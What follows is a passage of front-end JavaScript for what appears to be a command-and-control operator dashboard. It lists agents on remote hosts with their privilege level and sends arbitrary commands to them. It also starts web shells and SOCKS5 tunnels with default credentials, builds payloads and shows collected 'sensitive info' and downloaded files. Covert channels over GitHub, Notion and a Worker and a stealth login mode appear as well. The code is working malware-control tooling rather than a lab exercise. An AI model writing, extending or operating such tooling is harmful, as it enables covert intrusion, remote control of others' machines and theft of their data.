    stale_days:        parseInt(document.getElementById("s-stale")?.value || "7", 10) || 7,
    notion_databases:  _notionDBs,
    worker_urls:       document.getElementById("s-worker-urls")?.value.trim() || "",
    worker_secret:     document.getElementById("s-worker-secret")?.value || "",
    worker_path:       document.getElementById("s-worker-path")?.value.trim() || "",
  };
  const keepIdx = _tokenItems.filter(t => !t.full && t.idx != null).map(t => t.idx);
  if (!_tokenItems.length && _tokenCountAtLoad > 0) {
    payload.github_token = "-";
  } else if (addToks.length || keepIdx.length !== _tokenCountAtLoad) {
    payload.github_token_keep_indices = keepIdx;
    payload.github_token_add = addToks;
  }
  const nTok = document.getElementById("s-notion-token").value.trim();
  if (nTok) payload.notion_token = nTok;
  const pwd  = document.getElementById("s-webpwd").value;
  const user = document.getElementById("s-webuser").value.trim();
  if (pwd)  payload.web_password = pwd;
  if (user) payload.web_username = user;

  const r = await fetch("/api/settings", {
    method:  "POST",
    headers: { "Content-Type": "application/json" },
    body:    JSON.stringify(payload),
  });
  if (r.ok) {
    const el = document.getElementById("settings-status");
    el.style.color  = "var(--green)";
    el.textContent  = "✓ Saved. Refreshing agents…";
    toast("Settings saved", "success");
    await loadSettings();
    // Match on the warning marker, not on prose that translation may reword.
    const blocked = el && (el.textContent || "").includes("⚠ The Worker is configured");
    await refreshAgents();
    if (el && blocked) {
      el.style.color = "var(--red)";
      el.textContent = "⚠ The Worker is configured but the controller decryption password is empty: primary-channel (Worker) discovery was skipped and the dual channel cannot merge. Enter the decryption password.";
    } else if (el) {
      el.textContent = "✓ Saved.";
    }
  } else {
    toast("Save failed", "error");
  }
  return r.ok;
}

// ── Agent refresh & cleanup ────────────────────────────────────────────────

async function refreshAgents() {
  const btn = document.getElementById
    ? document.querySelector('[onclick="refreshAgents()"]') : null;
  if (btn) { btn.disabled = true; btn.textContent = "🔄 Refreshing…"; }
  S.agentsLoading = true;
  renderAgents();   // skeleton while the refresh round-trips
  try {
    const r = await fetch("/api/agents/refresh", { method: "POST" });
    const d = await r.json();
    S.agents = d.agents || [];
    _rebindSelectedAgent(S.agents);
    S.agentsLoading = false;
    renderAgents();
    loadStats();
    if ((d.warnings || []).includes("worker_discovery_skipped_no_c2_password")) {
      toast("The Worker is configured but the decryption password is empty, so primary-channel discovery was skipped. Set the controller decryption password in Settings.", "error");
    } else {
      toast(`${S.agents.length} agent(s) found`, "success");
    }
  } catch {
    S.agentsLoading = false;
    renderAgents();
    toast("Refresh failed", "error");
  } finally {
    if (btn) { btn.disabled = false; btn.textContent = "🔄 Refresh list"; }
  }
}

// ── Dashboard: KPI stats + recent activity ─────────────────────────────────
// (vibeprompts.dev: dashboards-sidebar-stat-cards / dashboards-activity-feed-panel)

function _setText(id, v) {
  const el = document.getElementById(id);
  if (el) el.textContent = v;
}

async function loadStats() {
  try {
    const r = await fetch("/api/stats");
    if (!r.ok) return;
    const d = await r.json();
    _setText("ms-agents", d.agents_total ?? "–");
    _setText("ms-online", d.agents_online ?? "–");
    _setText("kpi-agents", d.agents_total ?? "–");
    _setText("kpi-agents-delta", `${d.agents_online ?? 0} online · ${d.agents_offline ?? 0} offline`);
    _setText("kpi-online", d.agents_online ?? "–");
    _setText("kpi-online-delta", `${d.agents_idle ?? 0} idle · ${d.agents_offline ?? 0} offline`);
    _setText("kpi-msgs", d.messages_24h ?? "–");
    _setText("kpi-msgs-delta", `${d.messages_total ?? 0} messages`);
    _setText("kpi-cmds", d.commands_24h ?? "–");
    _setText("kpi-cmds-delta", `${d.files_total ?? 0} files indexed`);
  } catch { /* stats are cosmetic — never block the UI */ }
}

function relTime(ts) {
  if (!ts) return "";
  const t = new Date(ts).getTime();
  if (isNaN(t)) return "";
  const s = Math.floor((Date.now() - t) / 1000);
  if (s < 0)    return "just now";
  if (s < 60)   return `${s}s ago`;
  if (s < 3600) return `${Math.floor(s / 60)} min ago`;
  if (s < 86400) return `${Math.floor(s / 3600)} h ago`;
  return new Date(ts).toLocaleDateString();
}

const ACT_META = {
  command:              { icon: "⌨", cls: "ev-cmd" },
  file_to_agent:        { icon: "📤", cls: "ev-cmd" },
  login:                { icon: "🔑", cls: "ev-sys" },
  login_failed:         { icon: "🚫", cls: "ev-err" },
  builder_build:        { icon: "🔨", cls: "ev-build" },
  stowaway_admin_start: { icon: "▶", cls: "ev-build" },
  stowaway_admin_stop:  { icon: "⏹", cls: "ev-err" },
  wsshell_start:        { icon: "🖥", cls: "ev-build" },
  wsshell_connect:      { icon: "⚡", cls: "ev-build" },
  wsshell_stop:         { icon: "✖", cls: "ev-err" },
  killswitch_activate:  { icon: "☠", cls: "ev-err" },
  history_clear:        { icon: "🗑", cls: "ev-err" },
};

function _shortId(id) {
  return id && id.length > 12 ? `${id.slice(0, 10)}…` : (id || "");
}

async function loadActivity() {
  const tl = document.getElementById("activity-timeline");
  if (!tl) return;
  try {
    const r = await fetch("/api/audit?limit=8");
    if (!r.ok) throw 0;
    const d   = await r.json();
    const es  = d.entries || [];
    if (!es.length) {
      tl.innerHTML = '<div class="activity-empty">No activity yet — configure a channel and start working, and the timeline appears here.</div>';
      return;
    }
    tl.innerHTML = es.map(e => {
      const m    = ACT_META[e.action] || { icon: "•", cls: "ev-sys" };
      const who  = esc(e.operator || "op");
      const obj  = e.agent_id ? `<span class="ev-obj">${esc(_shortId(e.agent_id))}</span>` : "";
      const quote = e.detail
        ? `<div class="ev-quote" title="${esc(e.detail)}">${esc(e.detail.slice(0, 120))}</div>`
        : "";
      return `
        <div class="activity-entry">
          <span class="ev-marker ${m.cls}">${m.icon}</span>
          <div class="ev-body">
            <div class="ev-line"><b>${who}</b> ${esc(e.action)} ${obj}<span class="ev-ts">${relTime(e.ts)}</span></div>
            ${quote}
          </div>
        </div>`;
    }).join("");
  } catch {
    tl.innerHTML = '<div class="activity-empty">Failed to load activity</div>';
  }
}

function openAudit() {
  toast("See the FORANG audit panel for the audit log", "info"); return;
  switchTab("settings");
  const d = document.getElementById("audit-section");
  if (d) {
    d.open = true;
    d.scrollIntoView({ behavior: "smooth", block: "start" });
    loadAudit();
  }
}

async function cleanupIssues() {
  const r = await fetch("/api/issues/cleanup", { method: "POST" });
  const d = await r.json();
  toast((d.results || []).join(" | ") || d.message || "Cleanup complete", "info");
}

// ── Internal send helper ───────────────────────────────────────────────────

async function sendRaw(cmd) {
  if (!S.selectedAgent) return { ok: false, error: "no agent" };
  try {
    const r = await fetch("/api/command", {
      method:  "POST",
      headers: { "Content-Type": "application/json" },
      body:    JSON.stringify({ agent_id: S.selectedAgent.id, command: cmd }),
    });
    const d = await r.json().catch(() => ({}));
    if (!r.ok || d.error) return { ok: false, error: d.error || `HTTP ${r.status}` };
    return { ok: true, command_id: d.command_id };
  } catch (e) {
    return { ok: false, error: e.message || "network" };
  }
}

// ── Utilities ──────────────────────────────────────────────────────────────

function esc(str) {
  // `'` must be escaped too: several onclick handlers embed values inside
  // single-quoted JS strings — a filename containing ' would otherwise break
  // the inline script (and give a stored-XSS foothold).
  return String(str ?? "")
    .replace(/&/g, "&amp;").replace(/</g, "&lt;")
    .replace(/>/g, "&gt;").replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

function fmtSize(n) {
  if (n == null || isNaN(n)) return "? B";
  if (n < 1024)    return `${n} B`;
  if (n < 1048576) return `${(n/1024).toFixed(1)} KB`;
  return `${(n/1048576).toFixed(1)} MB`;
}

let _toastTimer;
function toast(msg, type = "info") {
  const el = document.getElementById("toast");
  el.textContent = msg;
  el.className   = `toast show ${type}`;
  clearTimeout(_toastTimer);
  _toastTimer = setTimeout(() => el.classList.remove("show"), 3500);
}

// ── xterm.js lazy loader ─────────────────────────────────────────────────────
// Only injected when Shell tab is opened for the first time.
// Loads LOCAL vendored copies first (offline/isolated labs work without any
// CDN access); falls back to the CDN only if the local files are missing.
let _xtermReady = false;
let _xtermLoading = null;   // in-flight Promise, prevents double-load

const XTERM_LOCAL = {
  css:  "/static/vendor/xterm/xterm.css",
  core: "/static/vendor/xterm/xterm.js",
  fit:  "/static/vendor/xterm/xterm-addon-fit.js",
};
const XTERM_CDN = {
  css:  "https://cdn.jsdelivr.net/npm/xterm@5.3.0/css/xterm.min.css",
  core: "https://cdn.jsdelivr.net/npm/xterm@5.3.0/lib/xterm.min.js",
  fit:  "https://cdn.jsdelivr.net/npm/xterm-addon-fit@0.8.0/lib/xterm-addon-fit.min.js",
};

function _loadScriptWithFallback(localSrc, cdnSrc) {
  return new Promise((resolve, reject) => {
    const s = document.createElement("script");
    s.src = localSrc;
    s.onload  = () => resolve();
    s.onerror = () => {
      // Local asset missing — try the CDN before giving up
      const c = document.createElement("script");
      c.src = cdnSrc;
      c.onload  = () => resolve();
      c.onerror = () => reject(new Error(`load failed: ${cdnSrc}`));
      document.head.appendChild(c);
    };
    document.head.appendChild(s);
  });
}

function _loadXterm() {
  if (_xtermReady) return Promise.resolve();
  if (_xtermLoading) return _xtermLoading;

  _xtermLoading = (async () => {
    // 1. CSS (local, CDN fallback is cosmetic-only — skip onerror here)
    const css = document.createElement("link");
    css.rel  = "stylesheet";
    css.href = XTERM_LOCAL.css;
    css.onerror = () => { css.href = XTERM_CDN.css; };
    document.head.appendChild(css);

    // 2. core, then 3. FitAddon (depends on core)
    await _loadScriptWithFallback(XTERM_LOCAL.core, XTERM_CDN.core);
    await _loadScriptWithFallback(XTERM_LOCAL.fit,  XTERM_CDN.fit);
    _xtermReady = true;
  })();

  return _xtermLoading;
}

// ── Init ───────────────────────────────────────────────────────────────────

async function loadVersion() {
  try {
    const r = await fetch("/api/version");
    if (!r.ok) return;
    const d = await r.json();
    const el = document.getElementById("build-id");
    if (!el) return;
    const rev = d.rev || "unknown";
    const when = (d.built_at || "").slice(0, 10);
    el.textContent = when ? `${rev} · ${when}` : rev;
    el.title = `rev=${rev} sha=${d.files_sha256 || "—"} poll=${d.always_poll ? "always" : "idle-90s"}`;
  } catch { /* footer is cosmetic */ }
}

(async () => {
  connectSSE();
  moveTabIndicator();
  loadStats();
  loadActivity();
  loadVersion();
  try {
    const r = await fetch("/api/agents?discover=1");
    const body = await r.json();
    S.agents = Array.isArray(body) ? body : (body.agents || []);
    if ((body.warnings || []).includes("worker_discovery_skipped_no_c2_password")) {
      toast("The Worker is configured but the decryption password is empty, so primary-channel discovery was skipped. Set the controller decryption password in Settings.", "error");
    }
  } catch {
    S.agents = [];
  }
  if (_authExpired) return;
  S.agentsLoading = false;
  renderAgents();
  updateTermStatus();
  // First-run convenience only: jump to Settings when nothing is configured.
  // (This used to run unconditionally, dumping operators with existing
  // agents onto the Settings tab on every page refresh.)
  if (!Array.isArray(S.agents) || S.agents.length === 0) {
    switchTab("settings");
  }
})();

// ── Library ────────────────────────────────────────────────────────────────

const LIB = {
  currentPath: null,
  currentName: null,
  currentIsText: false,
  unsaved: false,
  showPreview: false,
};

async function loadLibrary() {
  if (!S.selectedAgent) return;
  const r = await fetch(`/api/library/${S.selectedAgent.id}`);
  const d = await r.json();

  document.getElementById("lib-dir-path").textContent = d.dir || "—";

  const tree = document.getElementById("lib-tree-inner");
  if (!d.files || !d.files.length) {
    tree.innerHTML = '<div style="padding:16px;color:var(--text-muted);font-size:12px">No files yet</div>';
    return;
  }

  // Group by directory
  const groups = {};
  for (const f of d.files) {
    const dir = f.dir === "." ? "/" : f.dir;
    if (!groups[dir]) groups[dir] = [];
    groups[dir].push(f);
  }

  let html = "";
  for (const [dir, files] of Object.entries(groups).sort()) {
    html += `<div class="lib-group">
      <div class="lib-group-title">${esc(dir === "/" ? "📁 root" : "📁 " + dir)}</div>`;
    for (const f of files) {
      const icon   = f.is_note ? "📝" : (f.is_text ? "📄" : "📦");
      const active = LIB.currentPath === f.path ? " active" : "";
      // All files are clickable — click opens in right pane
      html += `<div class="lib-file-item${active}"
                    data-path="${esc(f.path)}" data-name="${esc(f.name)}"
                    data-text="${f.is_text}" data-note="${f.is_note}"
                    onclick="openFile('${esc(f.path)}','${esc(f.name)}',${f.is_text},${f.is_note})">
        <span class="lib-file-icon">${icon}</span>
        <span class="lib-file-name" title="${esc(f.path)}">${esc(f.name)}</span>
        <span class="lib-file-size">${fmtSize(f.size)}</span>
        <span class="lib-file-actions">
          <a href="/api/library/${S.selectedAgent.id}/get/${encodeURIComponent(f.path)}?dl=1"
             download="${esc(f.name)}" onclick="event.stopPropagation()" title="Download">⬇</a>
          <span onclick="event.stopPropagation();libRename('${esc(f.path)}','${esc(f.name)}')" title="Rename">✎</span>
          <span onclick="event.stopPropagation();libDelete('${esc(f.path)}')" title="Delete">🗑</span>
        </span>
      </div>`;
    }
    html += `</div>`;
  }
  tree.innerHTML = html;
}

// Open any file in the right pane.
// Text → editor. Binary → info panel with download button.
async function openFile(path, name, isText, isNote) {
  if (!S.selectedAgent) return;

  if (LIB.unsaved && LIB.currentPath) {
    if (!confirm("Discard unsaved changes?")) return;
  }

  // Highlight active in tree
  document.querySelectorAll(".lib-file-item").forEach(el =>
    el.classList.toggle("active", el.dataset.path === path));

  LIB.currentPath   = path;
  LIB.currentName   = name;
  LIB.currentIsText = isText;
  LIB.unsaved       = false;
  LIB.showPreview   = false;

  document.getElementById("lib-editor-empty").style.display  = "none";
  document.getElementById("lib-editor-wrap").style.display   = "flex";
  document.getElementById("lib-binary-pane").style.display   = "none";
  document.getElementById("lib-text-pane").style.display     = "none";
  document.getElementById("lib-editor-title").textContent    = name;
  document.getElementById("lib-editor-status").textContent   = "";

  // Update header download link
  const dlBtn = document.getElementById("lib-header-dl");
  dlBtn.href     = `/api/library/${S.selectedAgent.id}/get/${encodeURIComponent(path)}?dl=1`;
  dlBtn.download = name;

  if (!isText) {
    // Binary file → show info pane only; user can download via the ⬇ button
    const url = `/api/library/${S.selectedAgent.id}/get/${encodeURIComponent(path)}?dl=1`;
    document.getElementById("lib-binary-pane").style.display = "flex";
    document.getElementById("lib-binary-name").textContent   = name;
    document.getElementById("lib-binary-path").textContent   = path;
    const dlLink = document.getElementById("lib-binary-dl");
    dlLink.href        = url;
    dlLink.download    = name;
    dlLink.textContent = "⬇ Download";
    document.getElementById("lib-md-toggle").style.display   = "none";
    document.getElementById("lib-save-btn").style.display    = "none";
    document.getElementById("lib-editor-status").textContent = "";
    return;
  }

  // Text file → editor
  const r = await fetch(`/api/library/${S.selectedAgent.id}/read/${encodeURIComponent(path)}`);
  if (!r.ok) {
    const errData = await r.json().catch(() => ({}));
    if (r.status === 413) {
      // Too large to edit — show info pane with download only
      document.getElementById("lib-binary-pane").style.display = "flex";
      document.getElementById("lib-binary-name").textContent   = name;
      document.getElementById("lib-binary-path").textContent   = path;
      const dlLink = document.getElementById("lib-binary-dl");
      dlLink.href        = `/api/library/${S.selectedAgent.id}/get/${encodeURIComponent(path)}`;
      dlLink.download    = name;
      dlLink.textContent = "⬇ Download (file too large to edit)";
      document.getElementById("lib-md-toggle").style.display = "none";
      document.getElementById("lib-save-btn").style.display  = "none";
      document.getElementById("lib-editor-status").textContent = "⚠ File exceeds 512 KB edit limit";
      document.getElementById("lib-editor-status").style.color = "var(--yellow)";
    } else {
      toast(errData.error || "Cannot open file", "error");
    }
    return;
  }
  const d = await r.json();

  document.getElementById("lib-text-pane").style.display    = "flex";
  document.getElementById("lib-save-btn").style.display     = "inline-block";
  document.getElementById("lib-textarea").value             = d.content || "";
  document.getElementById("lib-textarea").style.display     = "block";
  document.getElementById("lib-md-preview").style.display   = "none";

  const mdToggle = document.getElementById("lib-md-toggle");
  mdToggle.style.display = path.endsWith(".md") ? "inline" : "none";
  document.getElementById("lib-preview-btn").textContent    = "👁 Preview";
}

function onEditorChange() {
  LIB.unsaved = true;
  document.getElementById("lib-editor-status").textContent = "● unsaved";
  document.getElementById("lib-editor-status").style.color = "var(--yellow)";
}

function handleEditorKey(e) {
  if ((e.ctrlKey || e.metaKey) && e.key === "s") {
    e.preventDefault();
    saveFile();
  }
  if (e.key === "Tab") {
    e.preventDefault();
    const ta = e.target;
    const start = ta.selectionStart;
    ta.value = ta.value.slice(0, start) + "  " + ta.value.slice(ta.selectionEnd);
    ta.selectionStart = ta.selectionEnd = start + 2;
    onEditorChange();
  }
}

async function saveFile() {
  if (!S.selectedAgent || !LIB.currentPath) return;
  const content = document.getElementById("lib-textarea").value;

  const r = await fetch(
    `/api/library/${S.selectedAgent.id}/write/${encodeURIComponent(LIB.currentPath)}`,
    { method: "PUT", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content }) }
  );
  const d = await r.json();

  if (d.deleted) {
    closeEditor(); loadLibrary();
    toast(d.message || "Empty note deleted", "info");
    return;
  }
  if (d.ok) {
    LIB.unsaved = false;
    document.getElementById("lib-editor-status").textContent = "✓ saved";
    document.getElementById("lib-editor-status").style.color = "var(--green)";
    loadLibrary();
  } else {
    toast(d.error || "Save failed", "error");
  }
}

function closeEditor() {
  if (LIB.unsaved && !confirm("Discard unsaved changes?")) return;
  LIB.currentPath = null;
  LIB.unsaved     = false;
  document.getElementById("lib-editor-empty").style.display = "flex";
  document.getElementById("lib-editor-wrap").style.display  = "none";
  document.querySelectorAll(".lib-file-item").forEach(el => el.classList.remove("active"));
}

function toggleMdPreview() {
  LIB.showPreview = !LIB.showPreview;
  const ta  = document.getElementById("lib-textarea");
  const pre = document.getElementById("lib-md-preview");
  const btn = document.getElementById("lib-preview-btn");
  if (LIB.showPreview) {
    // P2-12: sanitize markdown-rendered HTML to prevent stored XSS
    // (library notes are operator-authored but could contain injected HTML)
    const html = typeof marked !== "undefined"
      ? sanitizeHTML(marked.parse(ta.value)) : `<pre>${esc(ta.value)}</pre>`;
    pre.innerHTML = html;
    ta.style.display  = "none";
    pre.style.display = "block";
    btn.textContent   = "✎ Edit";
  } else {
    ta.style.display  = "block";
    pre.style.display = "none";
    btn.textContent   = "👁 Preview";
  }
}

async function newNote() {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  const r = await fetch(`/api/library/${S.selectedAgent.id}/note`, { method: "POST" });
  const d = await r.json();
  await loadLibrary();
  openFile(d.path, d.path.split("/").pop(), true, true);
  toast(`New note: ${d.path}`, "success");
}

async function newFile() {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  const name = prompt("File name:", "newfile.txt");
  if (!name || !name.trim()) return;
  const fname = name.trim();
  const r = await fetch(
    `/api/library/${S.selectedAgent.id}/write/${encodeURIComponent(fname)}`,
    { method: "PUT", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: "" }) }
  );
  const d = await r.json();
  if (d.ok) {
    await loadLibrary();
    openFile(fname, fname, true, false);
    toast(`Created: ${fname}`, "success");
  } else {
    toast(d.error || "Failed to create file", "error");
  }
}

async function libRename(path, oldName) {
  if (!S.selectedAgent) return;
  const dir     = path.includes("/") ? path.slice(0, path.lastIndexOf("/") + 1) : "";
  const newName = prompt("Rename to:", oldName);
  if (!newName || newName.trim() === oldName) return;
  const newPath = dir + newName.trim();

  // Read old content
  const r1 = await fetch(`/api/library/${S.selectedAgent.id}/read/${encodeURIComponent(path)}`);
  if (!r1.ok) { toast("Cannot read file for rename", "error"); return; }
  const { content } = await r1.json();

  // Write to new path
  const r2 = await fetch(
    `/api/library/${S.selectedAgent.id}/write/${encodeURIComponent(newPath)}`,
    { method: "PUT", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content }) }
  );
  const d2 = await r2.json();
  if (!d2.ok) { toast(d2.error || "Write failed", "error"); return; }

  // Delete old
  await fetch(
    `/api/library/${S.selectedAgent.id}/delete/${encodeURIComponent(path)}`,
    { method: "DELETE" }
  );

  if (LIB.currentPath === path) {
    LIB.currentPath = newPath;
    LIB.currentName = newName.trim();
    document.getElementById("lib-editor-title").textContent = newName.trim();
  }
  await loadLibrary();
  toast(`Renamed to ${newName.trim()}`, "success");
}

async function libUpload() {
  const input = document.getElementById("lib-upload-input");
  const file  = input.files[0];
  if (!file || !S.selectedAgent) return;
  const form = new FormData();
  form.append("file", file);
  toast(`Uploading ${file.name}…`, "info");
  const r = await fetch(`/api/library/${S.selectedAgent.id}/upload`, {
    method: "POST", body: form,
  });
  const d = await r.json();
  toast(d.ok ? `Uploaded: ${d.path}` : `Error: ${d.error}`,
        d.ok ? "success" : "error");
  if (d.ok) loadLibrary();
  input.value = "";
}

async function libDelete(path) {
  if (!confirm(`Delete ${path}?`)) return;
  if (LIB.currentPath === path) closeEditor();
  const r = await fetch(
    `/api/library/${S.selectedAgent.id}/delete/${encodeURIComponent(path)}`,
    { method: "DELETE" }
  );
  const d = await r.json();
  if (d.ok) { toast("Deleted", "success"); loadLibrary(); }
  else toast(d.error || "Delete failed", "error");
}

// Delete the file currently open in the editor
async function libDeleteCurrent() {
  if (!S.selectedAgent || !LIB.currentPath) return;
  if (!confirm(`Delete ${LIB.currentPath}?`)) return;
  const path = LIB.currentPath;
  closeEditor();
  const r = await fetch(
    `/api/library/${S.selectedAgent.id}/delete/${encodeURIComponent(path)}`,
    { method: "DELETE" }
  );
  const d = await r.json();
  if (d.ok) { toast("Deleted", "success"); loadLibrary(); }
  else toast(d.error || "Delete failed", "error");
}

// ── Report ─────────────────────────────────────────────────────────────────

let _reportData = null;

async function loadReport() {
  if (!S.selectedAgent) return;
  const el = document.getElementById("report-content");
  el.innerHTML = '<div style="color:var(--text-muted);padding:20px">Generating report…</div>';

  try {
    const r = await fetch(`/api/report/${S.selectedAgent.id}`);
    if (!r.ok) { el.innerHTML = `<div style="color:var(--red);padding:20px">Error ${r.status}: ${r.statusText}</div>`; return; }
    const text = await r.text();
    if (!text.trim()) {
      // Stealth mode: an expired session returns an empty 200 — guide the user to sign in again instead of raising a JSON error
      el.innerHTML = `<div style="color:var(--yellow);padding:20px">Session expired (empty response). Sign in again with <code>?login=USER&amp;pass=PASSWORD</code>, then refresh.</div>`;
      return;
    }
    _reportData = JSON.parse(text);
  } catch (e) {
    el.innerHTML = `<div style="color:var(--red);padding:20px">Network error: ${e}</div>`;
    return;
  }
  renderReport(_reportData);
  const si = document.getElementById("report-search");
  if (si) { si.value = ""; }
  const sc = document.getElementById("report-search-count");
  if (sc) sc.textContent = "";
}

// ── Report search / highlight ─────────────────────────────────────────────────
function reportSearch(query) {
  const content = document.getElementById("report-content");
  const countEl = document.getElementById("report-search-count");
  if (!content) return;

  // Remove old marks
  content.querySelectorAll("mark.rpt-hl").forEach(m => {
    m.replaceWith(document.createTextNode(m.textContent));
  });
  content.normalize();

  if (!query || query.length < 2) {
    if (countEl) countEl.textContent = query && query.length === 1 ? "≥2 chars" : "";
    return;
  }

  const pattern = new RegExp(query.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"), "gi");
  let count = 0;
  let firstMark = null;

  // Walk text nodes and wrap matches with <mark>
  const walker = document.createTreeWalker(content, NodeFilter.SHOW_TEXT, null);
  const nodesToProcess = [];
  let node;
  while ((node = walker.nextNode())) {
    if (pattern.test(node.textContent)) nodesToProcess.push(node);
    pattern.lastIndex = 0;
  }
  nodesToProcess.forEach(tn => {
    const frag = document.createDocumentFragment();
    let last = 0, m;
    pattern.lastIndex = 0;
    while ((m = pattern.exec(tn.textContent)) !== null) {
      frag.appendChild(document.createTextNode(tn.textContent.slice(last, m.index)));
      const mark = document.createElement("mark");
      mark.className = "rpt-hl";
      mark.textContent = m[0];
      frag.appendChild(mark);
      if (!firstMark) firstMark = mark;
      count++;
      last = pattern.lastIndex;
    }
    frag.appendChild(document.createTextNode(tn.textContent.slice(last)));
    tn.parentNode.replaceChild(frag, tn);
    pattern.lastIndex = 0;
  });

  if (countEl) countEl.textContent = count ? `${count}` : "0";
  if (firstMark) firstMark.scrollIntoView({ behavior: "smooth", block: "center" });
}

function renderReport(d) {
  const a   = d.agent || {};
  const el  = document.getElementById("report-content");

  const sec = (title, body) =>
    `<div class="rpt-section"><div class="rpt-section-title">${title}</div><div class="rpt-section-body">${body}</div></div>`;

  const table = rows => `<table class="rpt-table"><tbody>
    ${rows.map(([k,v]) => `<tr><td class="rpt-key">${k}</td><td class="rpt-val">${v}</td></tr>`).join("")}
    </tbody></table>`;

  const code = text => `<pre class="rpt-code">${esc(text || "—")}</pre>`;

  // Basic info
  const basicRows = [
    ["Hostname", esc(a.hostname || "?")],
    ["OS",       esc(a.os || "?")],
    ["Username", esc(a.username || "?")],
    ["Privilege", `<span class="${a.privilege==="root"?"rpt-root":"rpt-user"}">${esc(a.privilege||"?")}</span>`],
    ["Kernel",   esc(a.kernel || "?")],
    ["Arch",     esc(a.arch || "?")],
    ["Version",  esc(a.version || "?"), a.release_id ? ` <span class="rpt-ver-rel" title="Release tag">${esc(a.release_id)}</span>` : ""],
    ["Last Seen", esc(a.last_seen || "?")],
    ["Library",  `<code style="font-size:11px">${esc(d.library_dir||"")}</code>`],
  ];
  if (d.note) basicRows.push(["Note", `<em style="color:var(--accent)">${esc(d.note)}</em>`]);

  // Tunnel (Stowaway) section
  const tunnelSrvRunning = d.tunnel_server_running;
  const tunnelAgentActive = d.tunnel_agent_active;
  const socksPort  = esc(d.stowaway_socks || "1080");
  const tunnelIP   = esc(d.tunnel_ip || "");
  const listenPort = esc(d.tunnel_listen_port || "9998");
  const lastTunnelTs = esc(d.tunnel_agent_last_ts || "");

  let agentStateHtml;
  if (tunnelAgentActive) {
    agentStateHtml = `<span class="rpt-tunnel-active">🟢 Active</span>` +
      (lastTunnelTs ? `<span class="rpt-ts" style="margin-left:8px">since ${lastTunnelTs}</span>` : "");
  } else if (lastTunnelTs) {
    agentStateHtml = `<span class="rpt-tunnel-stopped">🔴 Stopped</span>` +
      `<span class="rpt-ts" style="margin-left:8px">last seen ${lastTunnelTs}</span>`;
  } else {
    agentStateHtml = `<span class="rpt-tunnel-none">⚫ Not deployed</span>`;
  }

  const tunnelRows = [
    ["Admin Server", tunnelSrvRunning
      ? `<span class="rpt-tunnel-active">🟢 Running</span><span class="rpt-ts" style="margin-left:8px">port ${listenPort}</span>`
      : `<span class="rpt-tunnel-stopped">⏹ Stopped</span>`],
    ["Agent Side", agentStateHtml],
  ];
  if (tunnelAgentActive && tunnelIP) {
    const su = esc(d.stowaway_socks_user || "s5admin");
    const sp = esc(d.stowaway_socks_pass || "123456");
    tunnelRows.push(["SOCKS5", `<code>${tunnelIP}:${socksPort}</code> — user: <code>${su}</code> pass: <code>${sp}</code>`]);
  } else if (!tunnelAgentActive && (tunnelIP || socksPort)) {
    tunnelRows.push(["SOCKS5 Config", `<code>${tunnelIP || "C2_SERVER"}:${socksPort}</code>`]);
  }

  // Command history — use response_to to link, fall back to command_history dict
  const cmdHistMap = d.command_history || {};
  const cmds = {};

  // First pass: collect all commands (from messages + from command_history)
  for (const m of d.messages || []) {
    if (m.is_command && m.command_id) {
      cmds[m.command_id] = { cmd: m.content, ts: m.timestamp, resps: [] };
    }
  }
  // Also include commands known from command_history but not in messages (e.g. Rust-sent)
  for (const [cid, ctxt] of Object.entries(cmdHistMap)) {
    if (!cmds[cid]) cmds[cid] = { cmd: ctxt, ts: "—", resps: [] };
  }
  // Second pass: attach responses
  for (const m of d.messages || []) {
    if (!m.is_command && m.response_to && cmds[m.response_to]) {
      cmds[m.response_to].resps.push(m.content);
    }
  }
  const orphans = (d.messages||[]).filter(m =>
    !m.is_command && m.response_to && !cmds[m.response_to]);

  let histHtml = "";
  const cmdList = Object.values(cmds);
  // Sort newest first (by timestamp descending, parse to Date for correctness)
  cmdList.sort((a, b) => {
    const ta = a.ts && a.ts !== "—" ? new Date(a.ts).getTime() : 0;
    const tb = b.ts && b.ts !== "—" ? new Date(b.ts).getTime() : 0;
    return tb - ta;
  });
  if (!cmdList.length && !orphans.length) {
    histHtml = '<div style="color:var(--text-muted)">No commands recorded</div>';
  } else {
    for (const item of cmdList) {
      histHtml += `<div class="rpt-cmd-block">
        <div class="rpt-cmd-line">
          <span class="rpt-cmd-text">&gt; ${esc(item.cmd)}</span>
          <span class="rpt-cmd-ts">${esc(item.ts)}</span>
        </div>
        ${item.resps.map(r => `<pre class="rpt-resp">${esc(r)}</pre>`).join("")}
      </div>`;
    }
    for (const m of orphans) {
      histHtml += `<div class="rpt-cmd-block">
        <div class="rpt-cmd-ts">[${esc(m.timestamp)}] ${esc(m.content)}</div>
      </div>`;
    }
  }

  // Downloaded files
  let dlHtml = d.downloaded_files?.length
    ? d.downloaded_files.map(f => `
        <div class="rpt-file-item">
          <span class="rpt-file-name">📦 ${esc(f.name)}</span>
          <code class="rpt-file-path">${esc(f.abs_path)}</code>
          <span class="rpt-file-meta">${fmtSize(f.size)} · ${esc(f.modified)}</span>
        </div>`).join("")
    : '<div style="color:var(--text-muted)">No files downloaded yet</div>';

  // Operator notes
  let notesHtml = d.operator_notes?.length
    ? d.operator_notes.map(n => `
        <div class="rpt-note-block">
          <div class="rpt-note-header">📝 ${esc(n.name)}
            <code style="font-size:10px;margin-left:8px">${esc(n.abs_path)}</code>
          </div>
          <div class="rpt-note-content">${esc(n.content)}</div>
        </div>`).join("")
    : '<div style="color:var(--text-muted)">No notes yet</div>';

  el.innerHTML = [
    sec("🖥 Basic Information", table(basicRows)),
    sec("🔗 Tunnel (Stowaway)", table(tunnelRows)),
    sec(`🔍 System Info <span class="rpt-badge">${d.sysinfo_snapshots} snapshots</span>`,
        d.sysinfo ? `<div class="rpt-ts">Collected: ${esc(d.sysinfo.collected_at)}</div>${code(d.sysinfo.content)}` : '<div style="color:var(--text-muted)">Not collected</div>'),
    sec(`🔑 Sensitive Info <span class="rpt-badge">${d.sensitive_snapshots} snapshots</span>`,
        d.sensitive ? `<div class="rpt-ts">Collected: ${esc(d.sensitive.collected_at)}</div>${code(d.sensitive.content)}` : '<div style="color:var(--text-muted)">Not collected</div>'),
    sec(`⌨ Command History <span class="rpt-badge">${cmdList.length} commands</span>`, histHtml),
